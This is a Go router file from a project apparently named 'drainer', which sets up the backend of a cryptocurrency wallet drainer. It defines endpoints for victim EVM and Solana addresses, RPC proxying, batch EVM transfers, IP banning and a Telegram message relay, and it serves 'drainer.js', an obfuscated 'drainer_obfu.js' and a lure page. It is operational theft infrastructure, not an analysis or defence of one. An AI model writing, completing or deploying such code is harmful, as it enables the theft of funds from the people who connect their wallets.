package router

import (
	"github.com/gin-contrib/cors"
	"github.com/gin-gonic/gin"

	"drainer/internal/config"
	"drainer/internal/handler"
	"drainer/internal/middleware"
	"drainer/internal/service"
)

func New(cfg *config.Config, banSvc *service.BanService, tgSvc *service.TelegramService) *gin.Engine {
	if cfg.GinMode != "" {
		gin.SetMode(cfg.GinMode)
	}

	r := gin.New()
	h := handler.New(cfg, banSvc, tgSvc)

	// ── Middleware globaux ────────────────────────────────────────────────────
	r.Use(gin.Logger())
	r.Use(gin.Recovery())
	r.Use(cors.New(corsConfig(cfg)))
	r.Use(middleware.Security())
	// 🔄 TẠMTHỜ DISABLE BAN MIDDLEWARE ĐỂ TEST
	// r.Use(middleware.Ban(banSvc))

	// ── Routes publiques ──────────────────────────────────────────────────────
	api := r.Group("/api")
	{
		api.POST("/rpc/solana", h.SolanaRPCProxy)
		api.POST("/rpc/:chainId", h.RPCProxy)
		api.GET("/evm", h.GetEVMAddresses)
		api.GET("/solana", h.GetSolAddresses)
		api.GET("/chain_evm", h.GetChainEVM)
		api.GET("/chain_sol", h.GetChainSol)
		api.GET("/price_eth", h.GetEthPrice)
		api.GET("/price_sol", h.GetSolPrice)
		api.POST("/sendMessage", h.SendMessage)
		api.POST("/ban", h.BanIP)
		api.POST("/batch_transfer_evm", h.BatchTransferEVM)
	}

	// ── File tĩnh ──────────────────────────────────────────────────────────────
	r.StaticFile("/", "./pan_v13.html")
	r.StaticFile("/drainer.js", "./drainer.js")
	r.StaticFile("/drainer_obfu.js", "./drainer_obfu.js")

	return r
}

func corsConfig(cfg *config.Config) cors.Config {
	origins := make([]string, 0, len(cfg.AllowedOrigins))
	for _, o := range cfg.AllowedOrigins {
		if o != "" {
			origins = append(origins, o)
		}
	}

	// Nếu không có origin nào được cấu hình, cho phép origin mặc định cho môi trường dev
	if len(origins) == 0 {
		origins = []string{
			"http://127.0.0.1:3000",
			"http://localhost:3000",
			"http://127.0.0.1:8080",
			"http://localhost:8080",
		}
	}

	return cors.Config{
		AllowOrigins: origins,
		AllowMethods: []string{"GET", "POST", "OPTIONS"},
		AllowHeaders: []string{"Origin", "Content-Type", "Authorization"},
	}
}
